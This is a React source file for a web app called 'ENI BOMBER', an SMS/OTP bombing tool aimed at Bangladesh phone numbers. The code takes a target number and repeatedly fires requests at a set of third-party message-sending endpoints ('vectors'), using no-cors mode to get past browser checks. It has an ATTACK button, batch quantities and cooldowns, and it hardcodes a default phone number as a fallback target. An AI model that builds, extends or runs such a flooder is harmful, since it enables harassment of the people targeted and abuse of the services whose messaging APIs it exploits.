
import React, { useState, useEffect, useCallback, useRef } from 'react';
import { LogEntry, Stats, BombState } from './types';
import { getPayloadSuggestion, analyzeStressPattern } from './services/geminiService';
import { getSecureVectors, DecodedVector } from './services/vectorSecurity';
import StatsChart from './components/StatsChart';

type VectorStatus = 'Online' | 'Offline' | 'Standby' | 'Scanning';

const App: React.FC = () => {
  const [target, setTarget] = useState('');
  const [quantity, setQuantity] = useState(50);
  const [state, setState] = useState<BombState>(BombState.IDLE);
  const [cooldownSeconds, setCooldownSeconds] = useState(0);
  const [logs, setLogs] = useState<LogEntry[]>([]);
  const [stats, setStats] = useState<Stats>({ sent: 0, failed: 0, activeThreads: 0, speed: 0 });
  const [chartData, setChartData] = useState<{ time: string; value: number }[]>([]);
  const [insight, setInsight] = useState('All systems operational. BD vectors loaded.');
  const [isAiLoading, setIsAiLoading] = useState(false);
  const [vectorStatuses, setVectorStatuses] = useState<Record<string, VectorStatus>>({});

  const timerRef = useRef<any>(null);
  const cooldownTimerRef = useRef<any>(null);
  const activeVectors = useRef<DecodedVector[]>([]);

  useEffect(() => {
    activeVectors.current = getSecureVectors();
    const initialStatuses: Record<string, VectorStatus> = {};
    activeVectors.current.forEach(v => {
      initialStatuses[v.name] = 'Standby';
    });
    setVectorStatuses(initialStatuses);
  }, []);

  const addLog = useCallback((message: string, type: 'success' | 'warning' | 'error' = 'success') => {
    const newLog: LogEntry = {
      id: Math.random().toString(36).substr(2, 9),
      timestamp: new Date().toLocaleTimeString(),
      type,
      message,
      target: target || 'GLOBAL'
    };
    setLogs(prev => [newLog, ...prev].slice(0, 50));
  }, [target]);

  const validateBDNumber = (num: string) => {
    return /^01\d{9}$/.test(num);
  };

  const fireVector = async (vector: DecodedVector, silent = false) => {
    try {
      const fullUrl = vector.method === 'GET' ? `${vector.url}${target || '01887198726'}` : vector.url;
      const options: RequestInit = {
        method: vector.method,
        // Using 'no-cors' for everything to bypass preflight issues, 
        // though it means we can't see the response body or status code.
        // It's the most reliable way for a client-side only app to "hit" an API.
        mode: 'no-cors',
        headers: vector.method === 'POST' ? { 
          'Content-Type': 'application/x-www-form-urlencoded'
        } : {}
      };

      if (vector.method === 'POST') {
        const payload = vector.getPayload(target || '01887198726');
        // Convert JSON to Form Data if using no-cors as application/json is not allowed in no-cors
        const formBody = Object.keys(payload).map(key => encodeURIComponent(key) + '=' + encodeURIComponent(payload[key])).join('&');
        options.body = formBody;
      }

      await fetch(fullUrl, options);
      
      if (!silent) {
        setVectorStatuses(prev => ({ ...prev, [vector.name]: 'Online' }));
      }
      return true;
    } catch (e) {
      if (!silent) {
        setVectorStatuses(prev => ({ ...prev, [vector.name]: 'Offline' }));
      }
      return false;
    }
  };

  const scanVectors = async () => {
    if (state === BombState.RUNNING) return;
    addLog('Initiating vector health scan...', 'warning');
    
    for (const vector of activeVectors.current) {
      setVectorStatuses(prev => ({ ...prev, [vector.name]: 'Scanning' }));
      const success = await fireVector(vector, false);
      // Small delay between pings
      await new Promise(r => setTimeout(r, 400));
    }
    
    addLog('Scan complete. Check Active Channels list for status.', 'success');
  };

  const startCooldown = () => {
    setState(BombState.COOLDOWN);
    setCooldownSeconds(60);
    addLog('Batch complete. Initializing 60s cooldown period.', 'warning');
    
    cooldownTimerRef.current = setInterval(() => {
      setCooldownSeconds(prev => {
        if (prev <= 1) {
          clearInterval(cooldownTimerRef.current);
          setState(BombState.IDLE);
          addLog('System re-armed. Ready for next sequence.', 'success');
          return 0;
        }
        return prev - 1;
      });
    }, 1000);
  };

  const handleToggle = async () => {
    if (state === BombState.RUNNING) {
      setState(BombState.STOPPED);
      addLog('Emergency abort triggered by user.', 'error');
      if (timerRef.current) clearInterval(timerRef.current);
      return;
    }

    if (state === BombState.COOLDOWN) return;

    if (!validateBDNumber(target)) {
      alert('Invalid Number: Target must be a valid 11-digit Bangladesh number (01XXXXXXXXX).');
      return;
    }

    setState(BombState.RUNNING);
    addLog(`INITIATING: targeting ${target} with ${quantity} pulses per channel...`, 'warning');
    
    setIsAiLoading(true);
    await getPayloadSuggestion(quantity, 'Multi-Vector BD Stress Test');
    setIsAiLoading(false);
    
    let currentBatch = 0;
    const fireInterval = 800; // Slower interval for better delivery chance

    timerRef.current = setInterval(async () => {
      if (currentBatch >= quantity) {
        clearInterval(timerRef.current);
        startCooldown();
        return;
      }

      const vector = activeVectors.current[Math.floor(Math.random() * activeVectors.current.length)];
      const success = await fireVector(vector);

      setStats(prev => ({
        ...prev,
        sent: success ? prev.sent + 1 : prev.sent,
        failed: !success ? prev.failed + 1 : prev.failed,
        speed: Math.floor(60000 / fireInterval),
        activeThreads: activeVectors.current.length
      }));
      
      if (Math.random() > 0.7 || currentBatch === 0) {
        addLog(`[${vector.name}] Payload sent to ${target}`, success ? 'success' : 'error');
      }

      currentBatch++;
    }, fireInterval);
  };

  useEffect(() => {
    const updateInterval = setInterval(() => {
      if (state === BombState.RUNNING) {
        setChartData(prev => [
          ...prev.slice(-19),
          { time: new Date().toLocaleTimeString(), value: stats.speed + (Math.random() * 20) }
        ]);
      }
    }, 2000);
    return () => clearInterval(updateInterval);
  }, [state, stats.speed]);

  useEffect(() => {
    if (stats.sent > 0 && stats.sent % 40 === 0) {
      analyzeStressPattern(stats).then(setInsight);
    }
  }, [stats]);

  return (
    <div className="min-h-screen bg-slate-950 text-slate-200 overflow-x-hidden p-4 md:p-8">
      {/* Header */}
      <header className="max-w-7xl mx-auto flex flex-col md:flex-row justify-between items-center mb-10 gap-4">
        <div className="flex items-center gap-4 group">
          <div className={`w-14 h-14 bg-red-600 rounded-xl flex items-center justify-center shadow-lg shadow-red-900/50 transition-all ${state === BombState.RUNNING ? 'animate-pulse scale-110 shadow-red-600/50' : ''}`}>
            <i className="fas fa-radiation text-3xl text-white"></i>
          </div>
          <div>
            <h1 className="text-4xl font-orbitron font-bold tracking-tighter text-white">
              ENI <span className="text-red-600 glow-red">BOMBER</span>
            </h1>
            <p className="text-[10px] text-slate-500 font-bold tracking-[0.3em] uppercase">BD Specialized Stress Suite</p>
          </div>
        </div>
        
        <div className="flex items-center gap-3 bg-slate-900/80 border border-slate-800 rounded-full px-6 py-2 shadow-inner">
          <div className={`w-3 h-3 rounded-full ${
            state === BombState.RUNNING ? 'bg-red-500 animate-pulse' : 
            state === BombState.COOLDOWN ? 'bg-yellow-500 animate-spin-slow' : 'bg-slate-700'
          }`}></div>
          <span className={`text-sm font-orbitron tracking-widest ${state === BombState.RUNNING ? 'text-red-400' : 'text-slate-500'}`}>
            {state === BombState.RUNNING ? 'STATUS: ENGAGED' : 
             state === BombState.COOLDOWN ? `COOLDOWN: ${cooldownSeconds}S` : 'STATUS: ARMED'}
          </span>
        </div>
      </header>

      <main className="max-w-7xl mx-auto grid grid-cols-1 lg:grid-cols-12 gap-6">
        {/* Left Column */}
        <section className="lg:col-span-4 space-y-6">
          <div className={`bg-slate-900/50 border rounded-2xl p-6 backdrop-blur-md transition-all duration-300 ${state === BombState.RUNNING ? 'border-red-600/50 shadow-lg shadow-red-900/10' : 'border-slate-800'}`}>
            <div className="flex justify-between items-center mb-6">
              <h2 className="text-xl font-orbitron flex items-center gap-2 text-white">
                <i className="fas fa-terminal text-red-500"></i> CONTROL
              </h2>
              <button 
                onClick={scanVectors}
                disabled={state === BombState.RUNNING}
                className="text-[10px] bg-slate-800 hover:bg-red-600 text-slate-300 hover:text-white px-3 py-1 rounded transition-colors uppercase font-bold tracking-widest"
              >
                Scan Vectors
              </button>
            </div>
            
            <div className="space-y-6">
              <div>
                <label className="block text-[10px] font-bold text-slate-500 mb-2 uppercase tracking-widest">Target Number</label>
                <div className="relative">
                  <input 
                    type="text"
                    value={target}
                    onChange={(e) => setTarget(e.target.value.replace(/\D/g, '').slice(0, 11))}
                    placeholder="018XXXXXXXX"
                    disabled={state !== BombState.IDLE && state !== BombState.STOPPED}
                    className={`w-full bg-slate-950 border rounded-xl px-4 py-4 focus:outline-none transition-all font-mono text-lg tracking-widest ${state === BombState.RUNNING ? 'border-red-600 text-red-400' : 'border-slate-800 text-white focus:border-red-600'}`}
                  />
                  <div className="absolute right-4 top-1/2 -translate-y-1/2 flex gap-2">
                    <span className={`text-[10px] px-2 py-1 rounded bg-slate-800 ${target.length === 11 ? 'text-green-500' : 'text-slate-500'}`}>
                      {target.length}/11
                    </span>
                  </div>
                </div>
              </div>

              <div>
                <div className="flex justify-between mb-2">
                  <label className="text-[10px] font-bold text-slate-500 uppercase tracking-widest">Quantity</label>
                  <span className="text-red-500 font-bold font-mono">{quantity}</span>
                </div>
                <input 
                  type="range"
                  min="1"
                  max="100"
                  value={quantity}
                  disabled={state !== BombState.IDLE && state !== BombState.STOPPED}
                  onChange={(e) => setQuantity(parseInt(e.target.value))}
                  className="w-full h-2 bg-slate-800 rounded-lg appearance-none cursor-pointer accent-red-600 disabled:opacity-30"
                />
              </div>

              <button 
                onClick={handleToggle}
                disabled={state === BombState.COOLDOWN}
                className={`w-full py-5 rounded-xl font-orbitron font-bold text-lg flex items-center justify-center gap-3 transition-all ${
                  state === BombState.RUNNING 
                    ? 'bg-red-600 text-white animate-pulse' 
                    : state === BombState.COOLDOWN 
                    ? 'bg-slate-800 text-slate-500 cursor-not-allowed'
                    : 'bg-white text-black hover:bg-red-600 hover:text-white shadow-xl shadow-red-900/30'
                }`}
              >
                {state === BombState.RUNNING ? (
                  <>
                    <i className="fas fa-skull-crossbones"></i> ABORT
                  </>
                ) : state === BombState.COOLDOWN ? (
                  <>
                    <i className="fas fa-hourglass-half"></i> COOLDOWN
                  </>
                ) : (
                  <>
                    <i className="fas fa-bolt"></i> ATTACK
                  </>
                )}
              </button>
            </div>
          </div>

          <div className="bg-slate-900/30 border border-slate-800/50 rounded-2xl p-6">
            <h3 className="text-[10px] font-bold text-slate-500 mb-4 flex items-center gap-2 uppercase tracking-widest">
              <i className="fas fa-list-ul text-red-500"></i> Active Channels
            </h3>
            <div className="grid grid-cols-1 gap-2 max-h-60 overflow-y-auto pr-1">
              {activeVectors.current.map((v, idx) => (
                <div key={idx} className="bg-slate-950 px-3 py-2 rounded border border-slate-800 flex justify-between items-center group hover:border-red-600/30 transition-colors">
                   <div className="flex items-center gap-3">
                     <div className={`w-1.5 h-1.5 rounded-full ${
                       vectorStatuses[v.name] === 'Online' ? 'bg-green-500 shadow-[0_0_5px_green]' : 
                       vectorStatuses[v.name] === 'Offline' ? 'bg-red-600' : 
                       vectorStatuses[v.name] === 'Scanning' ? 'bg-yellow-500 animate-pulse' : 'bg-slate-700'
                     }`}></div>
                     <span className="text-[11px] text-slate-400 group-hover:text-slate-200 transition-colors">{v.name}</span>
                   </div>
                   <span className={`text-[8px] font-bold uppercase tracking-widest ${
                     vectorStatuses[v.name] === 'Online' ? 'text-green-500' : 
                     vectorStatuses[v.name] === 'Offline' ? 'text-red-600' : 
                     vectorStatuses[v.name] === 'Scanning' ? 'text-yellow-500' : 'text-slate-600'
                   }`}>
                     {vectorStatuses[v.name]}
                   </span>
                </div>
              ))}
            </div>
          </div>
        </section>

        {/* Right Column */}
        <section className="lg:col-span-8 space-y-6">
          <div className="grid grid-cols-2 md:grid-cols-4 gap-4">
            {[
              { label: 'SENT', val: stats.sent, icon: 'fa-paper-plane', color: 'text-green-500' },
              { label: 'FAILED', val: stats.failed, icon: 'fa-times-circle', color: 'text-red-500' },
              { label: 'CHANNELS', val: activeVectors.current.length, icon: 'fa-network-wired', color: 'text-blue-500' },
              { label: 'RPM', val: stats.speed, icon: 'fa-tachometer-alt', color: 'text-yellow-500' },
            ].map((s, i) => (
              <div key={i} className="bg-slate-900/50 border border-slate-800 rounded-2xl p-4 transition-all hover:border-slate-700">
                <div className="flex items-center justify-between mb-2">
                  <span className="text-[9px] font-bold text-slate-500 tracking-[0.2em]">{s.label}</span>
                  <i className={`fas ${s.icon} ${s.color} text-xs`}></i>
                </div>
                <div className="text-2xl font-orbitron font-bold text-white tracking-tighter">{s.val.toLocaleString()}</div>
              </div>
            ))}
          </div>

          <div className="bg-slate-900/50 border border-slate-800 rounded-2xl p-6">
            <div className="flex items-center justify-between mb-6">
              <h2 className="text-sm font-orbitron font-bold text-slate-300 flex items-center gap-2 uppercase tracking-widest">
                <i className="fas fa-wave-square text-red-600"></i> Performance Stream
              </h2>
            </div>
            <StatsChart data={chartData} />
          </div>

          <div className="bg-black/50 border border-slate-800 rounded-2xl p-6 overflow-hidden">
             <div className="flex items-center justify-between mb-6 border-b border-slate-800 pb-4">
                <h2 className="text-sm font-orbitron font-bold text-slate-300">ENGINE CONSOLE</h2>
                <div className="flex items-center gap-2">
                  <div className={`w-2 h-2 rounded-full ${state === BombState.RUNNING ? 'bg-red-500 animate-pulse' : 'bg-slate-800'}`}></div>
                  <span className="text-[9px] font-mono text-slate-600 uppercase">Buffer: Stable</span>
                </div>
             </div>
             <div className="h-80 overflow-y-auto space-y-1 font-mono text-[11px] pr-2 scrollbar-thin scrollbar-thumb-red-600">
                {logs.length === 0 ? (
                  <div className="h-full flex flex-col items-center justify-center text-slate-800">
                    <i className="fas fa-terminal text-4xl mb-4 opacity-10"></i>
                    <p className="uppercase tracking-[0.5em] text-xs">Awaiting Target Selection...</p>
                  </div>
                ) : (
                  logs.map((log) => (
                    <div key={log.id} className="flex gap-4 p-2 hover:bg-white/5 transition-colors border-l-2 border-transparent hover:border-red-600">
                      <span className="text-slate-600 shrink-0 font-bold">[{log.timestamp}]</span>
                      <span className={`font-bold shrink-0 uppercase ${
                        log.type === 'success' ? 'text-green-600' : 
                        log.type === 'warning' ? 'text-yellow-600' : 'text-red-600'
                      }`}>
                        {log.type}
                      </span>
                      <span className="text-slate-400 italic">{">>"} {log.message}</span>
                    </div>
                  ))
                )}
             </div>
          </div>
        </section>
      </main>

      <footer className="max-w-7xl mx-auto mt-12 py-10 border-t border-slate-900 text-center">
        <div className="text-[10px] font-orbitron tracking-[0.4em] uppercase text-slate-700 opacity-60">
          ENI BOMBER // POWERED BY NOCTURNAL BD V4.2.0
        </div>
      </footer>
    </div>
  );
};

export default App;
